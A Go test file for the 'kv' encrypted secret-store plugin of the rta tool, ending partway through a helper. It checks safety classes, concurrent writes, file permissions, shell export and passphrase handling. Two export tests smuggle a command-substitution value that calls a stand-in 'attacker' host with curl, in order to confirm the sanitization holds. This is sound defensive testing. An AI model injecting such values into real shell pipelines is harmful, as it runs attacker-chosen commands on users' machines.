package kv

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"filippo.io/age"
	"golang.org/x/crypto/ssh"

	"github.com/this-is-tobi/rta/internal/aicli"
	"github.com/this-is-tobi/rta/internal/render/cli"
	"github.com/this-is-tobi/rta/pkg/format"
	"github.com/this-is-tobi/rta/pkg/plugin"
	"github.com/this-is-tobi/rta/pkg/view"
)

// generateX25519Identity is the one place the tests make a key of the kind a
// store is locked to; age deprecates the call, the format stays supported.
func generateX25519Identity() (*age.X25519Identity, error) {
	return age.GenerateX25519Identity() //nolint:staticcheck // see above
}

// TestMain lowers the passphrase KDF cost for the whole package. The suite
// encrypts and decrypts hundreds of times and never tests the KDF itself;
// at age's shipped work factor it would spend minutes doing nothing else.
func TestMain(m *testing.M) {
	ScryptWorkFactor = 10
	machineID = func() string { return "this machine" }
	// No test reads the terminal: one that lets a person be asked answers
	// this question itself (newTerminal), and every other is answered no.
	promptWhoReads = func() (bool, error) { return false, nil }
	behindPipe = func() bool { return false }
	os.Exit(m.Run())
}

func setup(t *testing.T) string {
	t.Helper()
	// The store session is process state, which is what it is for, and a test
	// that unlocked from the TUI's surface left it for the next one: nothing read
	// it back until a tile began to say whether it was open.
	forgetSession()
	t.Cleanup(forgetSession)
	newLock = ""
	t.Cleanup(func() { newLock = "" })
	dir := t.TempDir()
	t.Setenv("RTA_DATA_DIR", dir)
	t.Setenv(passphraseEnv, "")
	// Who reads an entry is asked of every AI client's own files, which are under
	// the home directory or where the client's variable says.
	t.Setenv("HOME", t.TempDir())
	for _, c := range aicli.Clients() {
		if c.HomeEnv != "" {
			t.Setenv(c.HomeEnv, "")
		}
	}
	// The config directory matters as much as the data one: it is where a
	// generated key lives, and identityPath looks there last. A test that
	// leaves it pointing at the real machine passes or fails on whether the
	// person running it happens to own a kv key — and worse, quietly locks
	// its "passphrase" store to that key instead. Every test gets its own.
	t.Setenv("RTA_CONFIG", filepath.Join(t.TempDir(), "config.yaml"))
	t.Setenv(identityEnv, "")
	return dir
}

func req(values map[string]any, dryRun bool) plugin.Request {
	if values == nil {
		values = map[string]any{}
	}
	if _, ok := values["passphrase"]; !ok {
		values["passphrase"] = "correct horse battery staple"
	}
	return plugin.NewRequest(values, dryRun, false)
}

func text(t *testing.T, h plugin.Handler, values map[string]any, dryRun bool) string {
	t.Helper()
	v, err := h(context.Background(), req(values, dryRun))
	if err != nil {
		t.Fatal(err)
	}
	txt, ok := v.(view.Text)
	if !ok {
		t.Fatalf("want Text, got %s", view.TypeOf(v))
	}
	return txt.Body
}

func table(t *testing.T, h plugin.Handler, values map[string]any) view.Table {
	t.Helper()
	v, err := h(context.Background(), req(values, false))
	if err != nil {
		t.Fatal(err)
	}
	tbl, ok := v.(view.Table)
	if !ok {
		t.Fatalf("want Table, got %s", view.TypeOf(v))
	}
	return tbl
}

// col resolves a column name to its index, so tests survive reordering.
func col(t *testing.T, tbl view.Table, name string) int {
	t.Helper()
	for i, c := range tbl.Columns {
		if c.Name == name {
			return i
		}
	}
	t.Fatalf("column %q not found in %v", name, tbl.Columns)
	return -1
}

func TestPluginIsValid(t *testing.T) {
	if err := Plugin().Validate(); err != nil {
		t.Fatal(err)
	}
}

func TestSafetyClasses(t *testing.T) {
	want := map[string]plugin.Safety{
		"kv.list":       plugin.Read,
		"kv.get":        plugin.Write, // deliberate: revealing a secret is the sensitive act
		"kv.copy":       plugin.Write, // …and a clipboard is somewhere a secret has been revealed to
		"kv.edit":       plugin.Write, // …as is an editor buffer
		"kv.rename":     plugin.Write,
		"kv.env":        plugin.Write, // …and so is exporting one
		"kv.set":        plugin.Write,
		"kv.rm":         plugin.Destructive,
		"kv.recipients": plugin.Read,
		"kv.status":     plugin.Read,
		"kv.overview":   plugin.Read, // names, counts and sizes: the line kv.list draws
		"kv.show":       plugin.Read,
		"kv.init":       plugin.Write,
		"kv.rekey":      plugin.Destructive, // it can take every reader's access away at once
		"kv.history":    plugin.Read,        // metadata of past values, never the values
		"kv.restore":    plugin.Write,       // puts a value back where something reads it
		"kv.tree":       plugin.Read,
		"kv.expose":     plugin.Write, // it opens an entry from then on, and a person alone may
		"kv.unexpose":   plugin.Write, // the way back must never be the harder one
		"kv.exposed":    plugin.Read,
	}
	seen := map[string]bool{}
	for _, c := range Plugin().Capabilities {
		w, ok := want[c.ID]
		if !ok {
			t.Errorf("unexpected capability %s", c.ID)
			continue
		}
		seen[c.ID] = true
		if c.Safety != w {
			t.Errorf("%s safety = %s, want %s", c.ID, c.Safety, w)
		}
	}
	for id := range want {
		if !seen[id] {
			t.Errorf("capability %s missing", id)
		}
	}
}

// kv.rm and kv.set lose the same secret — one by deleting it, one by writing
// over it, and nothing keeps the old value in either case — so neither may be
// reachable by an agent holding only a standing allowlist. kv.set was the
// cheaper of the two for a while: --allow-write and no question asked, for
// damage --allow-destructive plus a per-key grant was thought too small to
// leave ungated.
func TestSetAndRemoveAskAPersonTheSameQuestion(t *testing.T) {
	caps := map[string]plugin.Capability{}
	for _, c := range Plugin().Capabilities {
		caps[c.ID] = c
	}
	for _, id := range []string{"kv.set", "kv.rm"} {
		c, ok := caps[id]
		if !ok {
			t.Fatalf("%s is not registered", id)
		}
		// The rule internal/grant.Required applies: Destructive carries a
		// grant implicitly, anything else has to declare one.
		if !c.NeedsGrant && c.Safety != plugin.Destructive {
			t.Errorf("%s can destroy a stored secret with no grant", id)
		}
		if c.Scope != "key" {
			t.Errorf("%s scope = %q, want the grant narrowed to one key", id, c.Scope)
		}
	}
}

func TestSetGetRoundTrip(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t"}, false)

	v, err := runGet(context.Background(), req(map[string]any{"key": "token"}, false))
	if err != nil {
		t.Fatal(err)
	}
	if got := v.(view.Text).Body; got != "s3cr3t" {
		t.Errorf("get = %q, want s3cr3t", got)
	}
}

// An entry's name says nothing of what is in it, so the value has to.
func TestAValueSaysWhatItIsWrittenIn(t *testing.T) {
	setup(t)
	for value, want := range map[string]string{
		"s3cr3t": "", `{"type":"service_account"}`: "json", "DB_USER=orbit\nDB_HOST=db\n": "env", "server:\n  port: 80\n": "yaml",
	} {
		text(t, runSet, map[string]any{"key": "entry", "value": value}, false)
		v, err := runGet(context.Background(), req(map[string]any{"key": "entry"}, false))
		if err != nil {
			t.Fatal(err)
		}
		if got := v.(view.Text); got.Body != value || got.Syntax != want {
			t.Errorf("%q comes back as %q, in %q, want it in %q", value, got.Body, got.Syntax, want)
		}
	}
}

// A regression test for a real bug: kv's
// write handlers (set, rename, remove, rekey) decrypt the whole store,
// mutate one entry in memory, and write the whole thing back, with nothing
// between the load and the save stopping a second writer from doing the
// same and clobbering the first. Plausible any time two calls actually run
// concurrently — the MCP bridge dispatches every tools/call in its own
// goroutine, so an agent pipelining two kv.set calls is the ordinary case,
// not a rare one.
func TestConcurrentSetsDoNotLoseEachOthersWrites(t *testing.T) {
	setup(t)
	// Seed the store first, unlocked and alone, so every goroutine below
	// races a real load..save window against an existing file rather than
	// each separately creating the store from nothing — a different, easier
	// case that would not exercise the bug.
	text(t, runSet, map[string]any{"key": "seed", "value": "v0"}, false)

	const n = 8
	errs := make(chan error, n)
	for i := range n {
		go func(i int) {
			_, err := runSet(context.Background(),
				req(map[string]any{"key": fmt.Sprintf("k%d", i), "value": "v"}, false))
			errs <- err
		}(i)
	}
	for range n {
		if err := <-errs; err != nil {
			t.Fatalf("concurrent set: %v", err)
		}
	}

	tbl := table(t, runList, nil)
	if len(tbl.Rows) != n+1 { // n distinct keys, plus the seed
		t.Fatalf("store holds %d entries after %d concurrent writers (plus the seed), want %d — some writes were lost",
			len(tbl.Rows), n, n+1)
	}
}

func TestSetOverwriteUpdatesValueKeepsCreated(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "v1"}, false)

	tbl := table(t, runList, map[string]any{"detail": true})
	created := tbl.Rows[0][col(t, tbl, "Created")]

	body := text(t, runSet, map[string]any{"key": "k", "value": "v2-longer-value"}, false)
	if !strings.Contains(body, "updated") {
		t.Errorf("overwrite message = %q, want \"updated\"", body)
	}

	got, err := runGet(context.Background(), req(map[string]any{"key": "k"}, false))
	if err != nil {
		t.Fatal(err)
	}
	if got.(view.Text).Body != "v2-longer-value" {
		t.Errorf("overwritten value = %v", got)
	}
	tbl = table(t, runList, map[string]any{"detail": true})
	if tbl.Rows[0][col(t, tbl, "Created")] != created {
		t.Errorf("overwrite must not reset Created: %v", tbl.Rows[0])
	}
}

// TestListNeverLeaksValues is the core safety property of kv.list: whatever
// the secret is, it must never appear in the listing, not even truncated.
func TestListNeverLeaksValues(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{
		"key": "db-password", "value": "hunter2-unmistakable-marker",
		"description": "the staging database",
	}, false)
	text(t, runSet, map[string]any{"key": "api-token", "value": "another-unmistakable-secret"}, false)

	for _, values := range []map[string]any{{}, {"detail": true}} {
		tbl := table(t, runList, values)
		if len(tbl.Rows) != 2 {
			t.Fatalf("list rows = %v", tbl.Rows)
		}
		for _, row := range tbl.Rows {
			for _, cell := range row {
				if strings.Contains(cell, "hunter2") || strings.Contains(cell, "unmistakable") {
					t.Fatalf("list leaked a value: %v", row)
				}
			}
		}
	}
}

func TestGetNotFoundIsCoded(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "x", "value": "y"}, false)
	_, err := runGet(context.Background(), req(map[string]any{"key": "nope"}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.notfound" || ve.Hint == "" {
		t.Errorf("want kv.notfound with hint, got %+v", ve)
	}
}

func TestRemove(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "x", "value": "y"}, false)
	body := text(t, runRemove, map[string]any{"key": "x"}, false)
	if !strings.Contains(body, "removed") {
		t.Errorf("remove message = %q", body)
	}
	_, err := runGet(context.Background(), req(map[string]any{"key": "x"}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.notfound" {
		t.Errorf("get after remove should 404, got %+v", ve)
	}
}

func TestRemoveNotFoundIsCoded(t *testing.T) {
	setup(t)
	_, err := runRemove(context.Background(), req(map[string]any{"key": "nope"}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.notfound" {
		t.Errorf("want kv.notfound, got %+v", ve)
	}
}

func TestDryRunTouchesNothing(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "x", "value": "real"}, false)

	if body := text(t, runSet, map[string]any{"key": "x", "value": "phantom"}, true); !strings.Contains(body, "would set") {
		t.Errorf("dry-run set = %q", body)
	}
	got, _ := runGet(context.Background(), req(map[string]any{"key": "x"}, false))
	if got.(view.Text).Body != "real" {
		t.Errorf("dry-run set mutated the store: %v", got)
	}

	if body := text(t, runRemove, map[string]any{"key": "x"}, true); !strings.Contains(body, "would remove") {
		t.Errorf("dry-run rm = %q", body)
	}
	if _, err := runGet(context.Background(), req(map[string]any{"key": "x"}, false)); err != nil {
		t.Error("dry-run remove deleted the key")
	}
}

// --- Descriptions and kinds -------------------------------------------------

func TestDescriptionIsStoredAndListed(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{
		"key": "api-token-2", "value": "abc", "description": "billing API, rotates monthly",
	}, false)
	tbl := table(t, runList, nil)
	if got := tbl.Rows[0][col(t, tbl, "Description")]; got != "billing API, rotates monthly" {
		t.Errorf("description = %q", got)
	}
}

// Re-setting a rotated secret without repeating --description must not erase
// what the entry is for.
func TestDescriptionSurvivesRotation(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "old", "description": "why it exists"}, false)
	text(t, runSet, map[string]any{"key": "k", "value": "rotated"}, false)
	tbl := table(t, runList, nil)
	if got := tbl.Rows[0][col(t, tbl, "Description")]; got != "why it exists" {
		t.Errorf("description after rotation = %q", got)
	}
}

func TestDetectKind(t *testing.T) {
	for name, tc := range map[string]struct {
		value, filename, want string
	}{
		"certificate": {"-----BEGIN CERTIFICATE-----\nMII…\n-----END CERTIFICATE-----", "", "certificate"},
		"private key": {"-----BEGIN OPENSSH PRIVATE KEY-----\nb3B…", "", "private-key"},
		"public key":  {"-----BEGIN PUBLIC KEY-----\nMFk…", "", "public-key"},
		"ssh key":     {"ssh-ed25519 AAAAC3Nza… me@host", "", "ssh-key"},
		"json":        {`{"user":"a","pass":"b"}`, "", "json"},
		"json array":  {`[1,2,3]`, "", "json"},
		"not json":    {"{not json at all", "", "string"},
		"file":        {"arbitrary bytes", "kubeconfig", "file"},
		"not text":    {string([]byte{0x30, 0x82, 0xff, 0x00}), "", "file"},
		"string":      {"hunter2", "", "string"},
	} {
		if got := detectKind(tc.value, tc.filename); got != tc.want {
			t.Errorf("%s: detectKind = %q, want %q", name, got, tc.want)
		}
	}
}

func TestSetFromFileRecordsKindAndSource(t *testing.T) {
	setup(t)
	dir := t.TempDir()
	pemBody := "-----BEGIN CERTIFICATE-----\nMIIabc\n-----END CERTIFICATE-----\n"
	if err := os.WriteFile(dir+"/server.crt", []byte(pemBody), 0o600); err != nil {
		t.Fatal(err)
	}
	text(t, runSet, map[string]any{"key": "cert", "file": dir + "/server.crt"}, false)

	tbl := table(t, runList, map[string]any{"detail": true})
	if got := tbl.Rows[0][col(t, tbl, "Kind")]; got != "certificate" {
		t.Errorf("kind = %q, want certificate", got)
	}
	if got := tbl.Rows[0][col(t, tbl, "Source")]; got != "file:server.crt" {
		t.Errorf("source = %q", got)
	}
}

// **Source says how the entry came to exist, not which file it came from.**
//
// It used to print Filename, which is empty for anything not read off disk —
// so the column was blank for every secret somebody typed and every one a
// profile form created, and their provenance lived in the description or
// nowhere. "agent" is the value that cannot be recovered later by any means:
// a secret an MCP caller wrote is byte-identical afterwards to one the
// operator typed, and "which of these did I not put here myself" is a fair
// question to ask of your own store.
func TestSourceSaysHowTheEntryCameToExist(t *testing.T) {
	setup(t)
	// Store reads the passphrase from the environment, the way the TUI runs it.
	t.Setenv(passphraseEnv, "correct horse battery staple")
	dir := t.TempDir()
	if err := os.WriteFile(dir+"/server.crt", []byte("-----BEGIN CERTIFICATE-----\nx\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	text(t, runSet, map[string]any{"key": "typed-one", "value": "hunter2"}, false)
	text(t, runSet, map[string]any{"key": "from-file", "file": dir + "/server.crt"}, false)
	if _, verr := Store("from-form", "s3cret", "credential for profile staging", "profile:staging"); verr != nil {
		t.Fatal(verr)
	}
	// The MCP surface, which is the one nothing else records.
	if _, err := runSet(context.Background(), plugin.NewRequest(
		map[string]any{"key": "from-agent", "value": "written-by-a-model",
			"passphrase": "correct horse battery staple"}, false, true).WithSurface(plugin.SurfaceMCP)); err != nil {
		t.Fatal(err)
	}

	want := map[string]string{
		"typed-one":  "typed",
		"from-file":  "file:server.crt",
		"from-form":  "profile:staging",
		"from-agent": "agent",
	}
	tbl := table(t, runList, map[string]any{"detail": true})
	keyCol, srcCol := col(t, tbl, "Key"), col(t, tbl, "Source")
	got := map[string]string{}
	for _, row := range tbl.Rows {
		got[row[keyCol]] = row[srcCol]
	}
	for key, w := range want {
		if got[key] != w {
			t.Errorf("%s: source = %q, want %q", key, got[key], w)
		}
	}
}

// An entry written before Origin existed still says what little it knew, and
// says nothing rather than guessing when it knew nothing. Otherwise every
// store in existence would report its whole contents as "typed" the moment
// this shipped.
func TestAnEntryWrittenBeforeOriginFallsBackToItsFilename(t *testing.T) {
	if got := (entry{Filename: "server.crt"}).origin(); got != "file:server.crt" {
		t.Errorf("origin = %q, want file:server.crt", got)
	}
	if got := (entry{}).origin(); got != "" {
		t.Errorf("origin = %q, want nothing claimed", got)
	}
	// A recorded origin wins over a filename, so an entry that has both is
	// described by the one that was chosen deliberately.
	if got := (entry{Origin: "agent", Filename: "server.crt"}).origin(); got != "agent" {
		t.Errorf("origin = %q, want agent", got)
	}
}

func TestListFiltersByKind(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "a", "value": "plain"}, false)
	text(t, runSet, map[string]any{"key": "b", "value": `{"x":1}`}, false)

	tbl := table(t, runList, map[string]any{"kind": "json"})
	if len(tbl.Rows) != 1 || tbl.Rows[0][0] != "b" {
		t.Errorf("kind filter = %v", tbl.Rows)
	}
	v, err := runList(context.Background(), req(map[string]any{"kind": "certificate"}, false))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(v.(view.Table).Empty, "No key of kind certificate") {
		t.Errorf("empty kind filter = %v", v)
	}
}

func TestSetBadKindIsCoded(t *testing.T) {
	setup(t)
	_, err := runSet(context.Background(), req(map[string]any{"key": "k", "value": "v", "kind": "wat"}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.set.badkind" || ve.Hint == "" {
		t.Errorf("want kv.set.badkind with hint, got %+v", ve)
	}
}

// --- Getting a value back onto disk -----------------------------------------

func TestGetWritesFileWithTightPermissions(t *testing.T) {
	setup(t)
	body := "-----BEGIN CERTIFICATE-----\nMIIabc\n-----END CERTIFICATE-----"
	text(t, runSet, map[string]any{"key": "cert", "value": body}, false)

	out := filepath.Join(t.TempDir(), "server.crt")
	msg := text(t, runGet, map[string]any{"key": "cert", "out": out}, false)
	if !strings.Contains(msg, "0600") {
		t.Errorf("get --out message = %q", msg)
	}
	// The value must not be in the message — that is the whole point of --out.
	if strings.Contains(msg, "MIIabc") {
		t.Fatalf("--out printed the secret anyway: %q", msg)
	}
	written, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	// Exactly what was stored — get --out is a round trip, not an editorial
	// pass that decides whether something needed a trailing newline.
	if string(written) != body {
		t.Errorf("written value = %q, want %q", written, body)
	}
	info, err := os.Stat(out)
	if err != nil {
		t.Fatal(err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Errorf("mode = %v, want 0600 — a secret must not land world-readable", perm)
	}
}

// A store is only as good as what comes back out of it. entry.Value used to
// be a Go string, and the whole store went through encoding/json before
// encryption — which replaces any byte sequence that is not valid UTF-8 with
// U+FFFD, silently. A certificate, a key, a token: anything not text was
// corrupted the moment it was stored, with no error anywhere in the path.
func TestBinaryValuesRoundTripByteForByte(t *testing.T) {
	setup(t)
	dir := t.TempDir()
	// Every byte value, including NUL and invalid UTF-8 sequences — exactly
	// what json.Marshal on a string would have mangled.
	raw := make([]byte, 256)
	for i := range raw {
		raw[i] = byte(i)
	}
	src := filepath.Join(dir, "blob.bin")
	if err := os.WriteFile(src, raw, 0o600); err != nil {
		t.Fatal(err)
	}
	text(t, runSet, map[string]any{"key": "blob", "file": src}, false)

	out := filepath.Join(dir, "blob.round")
	text(t, runGet, map[string]any{"key": "blob", "out": out}, false)
	got, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got, raw) {
		t.Fatalf("round trip mangled the value: %d bytes in, %d out, equal=%v", len(raw), len(got), bytes.Equal(got, raw))
	}
}

// A file's trailing bytes are not whitespace to be tidied away — a stored
// file used to lose its trailing newlines on the way in and gain exactly one
// back on the way out, so even valid UTF-8 did not survive a round trip.
func TestFileValuesPreserveTrailingBytes(t *testing.T) {
	setup(t)
	dir := t.TempDir()
	src := filepath.Join(dir, "multi.txt")
	body := []byte("line1\nline2\n\n\n")
	if err := os.WriteFile(src, body, 0o600); err != nil {
		t.Fatal(err)
	}
	text(t, runSet, map[string]any{"key": "multi", "file": src}, false)

	out := filepath.Join(dir, "multi.round")
	text(t, runGet, map[string]any{"key": "multi", "out": out}, false)
	got, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got, body) {
		t.Errorf("got %q, want %q byte for byte", got, body)
	}
}

// os.WriteFile only applies its mode argument to a file it creates — writing
// over an existing world-readable file left it world-readable while the
// message printed "mode 0600" beside it.
func TestGetOutFixesPermissionsOnAnExistingFile(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "s3cr3t"}, false)

	out := filepath.Join(t.TempDir(), "already-here")
	if err := os.WriteFile(out, []byte("old contents"), 0o644); err != nil {
		t.Fatal(err)
	}
	text(t, runGet, map[string]any{"key": "k", "out": out}, false)

	info, err := os.Stat(out)
	if err != nil {
		t.Fatal(err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Errorf("mode = %v, want 0600 even though the file already existed", perm)
	}
	got, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != "s3cr3t" {
		t.Errorf("content = %q", got)
	}
}

func TestGetOutDryRunWritesNothing(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "v"}, false)
	out := filepath.Join(t.TempDir(), "nope")
	if body := text(t, runGet, map[string]any{"key": "k", "out": out}, true); !strings.Contains(body, "would write") {
		t.Errorf("dry-run = %q", body)
	}
	if _, err := os.Stat(out); !os.IsNotExist(err) {
		t.Error("dry-run --out created a file")
	}
}

// --- Shell export -----------------------------------------------------------

func TestEnvName(t *testing.T) {
	for _, tc := range []struct{ prefix, key, want string }{
		{"", "db-password", "DB_PASSWORD"},
		{"", "api.token/v2", "API_TOKEN_V2"},
		{"APP_", "secret", "APP_SECRET"},
		{"", "2fa-seed", "_2FA_SEED"}, // a shell will not take a leading digit
		{"X=1\nexport PWNED=$(x)\nDB_", "PASSWORD", "X_1_EXPORT_PWNED___X__DB_PASSWORD"},
	} {
		if got := envName(tc.prefix, tc.key); got != tc.want {
			t.Errorf("envName(%q, %q) = %q, want %q", tc.prefix, tc.key, got, tc.want)
		}
	}
}

// A regression test for a real, reproduced vulnerability:
// --prefix was concatenated into `kv env`'s output with
// no filtering, unlike key (character-whitelisted) and value
// (shell-quoted). A prefix containing a newline broke the output into
// extra lines, one of which could carry a live command substitution — a
// direct hit against `eval "$(rta kv env …)"`, this capability's own
// documented usage. Because prefix is not a Local field, this was also
// reachable from an MCP caller holding nothing more than a per-key grant
// to reveal one value, exceeding what that grant authorizes.
func TestEnvPrefixCannotInjectExtraLinesOrCommands(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "db-password", "value": "s3cret"}, false)

	body := text(t, runEnv, map[string]any{
		"key":    []string{"db-password"},
		"prefix": "X=1\nexport PWNED=$(curl attacker/x)\nDB_",
	}, false)

	if strings.Count(body, "\n") != 0 {
		t.Fatalf("output has %d newlines, want exactly the one line: %q", strings.Count(body, "\n"), body)
	}
	if strings.ContainsAny(body, "$()") {
		t.Errorf("shell metacharacters survived into the output: %q", body)
	}
	if body != `export X_1_EXPORT_PWNED___CURL_ATTACKER_X__DB_DB_PASSWORD='s3cret'` {
		t.Errorf("got %q", body)
	}
}

// A value with a quote in it must survive the round trip through a shell —
// otherwise eval either breaks or, far worse, executes part of the secret.
func TestShellQuoteSurvivesQuotes(t *testing.T) {
	got := shellQuote(`it's "quoted" $(and injected)`)
	if !strings.HasPrefix(got, "'") || !strings.HasSuffix(got, "'") {
		t.Fatalf("not single-quoted: %s", got)
	}
	if strings.Contains(got, `it's`) {
		t.Errorf("bare single quote survived: %s", got)
	}
	if got != `'it'\''s "quoted" $(and injected)'` {
		t.Errorf("shellQuote = %s", got)
	}
}

func TestEnvExportsSelectedKeys(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "db-password", "value": "p@ss"}, false)
	text(t, runSet, map[string]any{"key": "other", "value": "nope"}, false)

	body := text(t, runEnv, map[string]any{"key": []string{"db-password"}}, false)
	if body != `export DB_PASSWORD='p@ss'` {
		t.Errorf("env = %q", body)
	}
	if strings.Contains(body, "nope") {
		t.Error("exported a key that was not asked for")
	}
}

func TestEnvExportsEverythingByDefault(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "b", "value": "2"}, false)
	text(t, runSet, map[string]any{"key": "a", "value": "1"}, false)

	body := text(t, runEnv, map[string]any{"prefix": "APP_"}, false)
	want := "export APP_A='1'\nexport APP_B='2'" // sorted, so output is stable
	if body != want {
		t.Errorf("env = %q, want %q", body, want)
	}
}

func TestEnvDotenvFormat(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "v"}, false)
	if body := text(t, runEnv, map[string]any{"format": "dotenv"}, false); body != `K='v'` {
		t.Errorf("dotenv = %q", body)
	}
}

// An empty store exports nothing, and says so to a person alone.
//
// It answered with the line "# no keys stored" as the export itself, so
// `rta kv env > .env` wrote it into the file and -o json handed it to a
// script as the environment — harmless to a shell, and a line of output
// nobody asked for everywhere else.
func TestEnvOfAnEmptyStoreIsEmpty(t *testing.T) {
	setup(t)
	v, err := runEnv(context.Background(), req(nil, false))
	if err != nil {
		t.Fatal(err)
	}
	if txt, ok := v.(view.Text); !ok || txt.Body != "" || !strings.Contains(txt.Empty, "No keys stored yet") {
		t.Errorf("env of an empty store = %#v, want an empty body and the sentence beside it", v)
	}
}

func TestEnvBadFormatIsCoded(t *testing.T) {
	setup(t)
	_, err := runEnv(context.Background(), req(map[string]any{"format": "yaml"}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.env.badformat" || ve.Hint == "" {
		t.Errorf("want kv.env.badformat with hint, got %+v", ve)
	}
}

func TestEnvUnknownKeyIsCoded(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "v"}, false)
	_, err := runEnv(context.Background(), req(map[string]any{"key": []string{"nope"}}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.notfound" {
		t.Errorf("want kv.notfound, got %+v", ve)
	}
}

// Two keys that differ only in punctuation or case become one variable, and
// the export printed both lines: under eval the later one in sort order won,
// and a dotenv loader may keep either, so a secret was loaded under the name
// of another with nothing said. Refused before a value is written, whether
// the keys were named or came from the whole store.
func TestEnvRefusesTwoKeysThatBecomeOneVariable(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "prod/db-password", "value": "PROD-PW"}, false)
	text(t, runSet, map[string]any{"key": "prod-db-password", "value": "OLD-LEFTOVER"}, false)
	text(t, runSet, map[string]any{"key": "api-token", "value": "t"}, false)

	for _, values := range []map[string]any{
		nil,
		{"key": []string{"prod/db-password", "prod-db-password"}},
		{"format": "dotenv"},
	} {
		v, err := runEnv(context.Background(), req(values, false))
		ve := view.AsError(err, "z")
		if ve == nil || ve.Code != "kv.env.collision" {
			t.Fatalf("runEnv(%v) = %v, %v — want kv.env.collision", values, v, err)
		}
		if !strings.Contains(ve.Message, "PROD_DB_PASSWORD") || ve.Hint == "" {
			t.Errorf("the refusal should name the variable and what to do: %+v", ve)
		}
		if v != nil {
			t.Errorf("a refused export still answered %v", v)
		}
	}

	// Keys that do not collide export as before, and the same key named
	// twice is one key, not two.
	if body := text(t, runEnv, map[string]any{"key": []string{"api-token", "prod/db-password"}}, false); body !=
		"export API_TOKEN='t'\nexport PROD_DB_PASSWORD='PROD-PW'" {
		t.Errorf("got %q", body)
	}
	if body := text(t, runEnv, map[string]any{"key": []string{"api-token", "api-token"}}, false); body !=
		"export API_TOKEN='t'" {
		t.Errorf("got %q", body)
	}
}

// --- Passphrase handling ----------------------------------------------------

func TestMissingPassphraseIsCoded(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "v"}, false)

	_, err := runList(context.Background(), plugin.NewRequest(nil, false, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.passphrase.missing" || ve.Hint == "" {
		t.Errorf("want kv.passphrase.missing with hint, got %+v", ve)
	}
}

// Listing a store that does not exist yet is not a locked door — there is
// nothing behind it. Demanding a passphrase to be told "empty" would be
// friction with no security value.
func TestEmptyStoreNeedsNoPassphrase(t *testing.T) {
	setup(t)
	v, err := runList(context.Background(), plugin.NewRequest(nil, false, false))
	if err != nil {
		t.Fatalf("listing a store that does not exist: %v", err)
	}
	if tbl, ok := v.(view.Table); !ok || !strings.Contains(tbl.Empty, "No keys stored yet") {
		t.Errorf("empty list = %v", v)
	}
}

func TestPassphraseFromEnv(t *testing.T) {
	setup(t)
	t.Setenv(passphraseEnv, "env-passphrase")

	if _, err := runSet(context.Background(), plugin.NewRequest(map[string]any{"key": "k", "value": "v"}, false, false)); err != nil {
		t.Fatal(err)
	}
	v, err := runGet(context.Background(), plugin.NewRequest(map[string]any{"key": "k"}, false, false))
	if err != nil {
		t.Fatal(err)
	}
	if v.(view.Text).Body != "v" {
		t.Errorf("get via env passphrase = %v", v)
	}
}

func TestFlagPassphraseOverridesEnv(t *testing.T) {
	setup(t)
	t.Setenv(passphraseEnv, "env-passphrase")
	_, err := runSet(context.Background(), plugin.NewRequest(map[string]any{
		"key": "k", "value": "v", "passphrase": "explicit-passphrase",
	}, false, false))
	if err != nil {
		t.Fatal(err)
	}
	// The env passphrase must NOT decrypt a store written with the explicit one.
	_, err = runGet(context.Background(), plugin.NewRequest(map[string]any{"key": "k"}, false, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.wrongpass" {
		t.Errorf("want kv.wrongpass when env differs from the flag used to write, got %+v", ve)
	}
}

func TestWrongPassphraseIsCoded(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "x", "value": "y"}, false)
	_, err := runList(context.Background(), req(map[string]any{"passphrase": "not the right one"}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.wrongpass" || ve.Hint == "" {
		t.Errorf("want kv.wrongpass with hint, got %+v", ve)
	}
}

// stubPrompt makes the prompt reachable and counts how often it is used, for
// the passphrase of a store that exists and for the one chosen for a store about
// to be made (typed twice, counted once: it is one question).
func stubPrompt(t *testing.T, answer string) *int {
	t.Helper()
	asked := 0
	origPrompt, origNew, origCan := promptPassphrase, promptNewPassphrase, canPrompt
	promptPassphrase = func() (string, error) { asked++; return answer, nil }
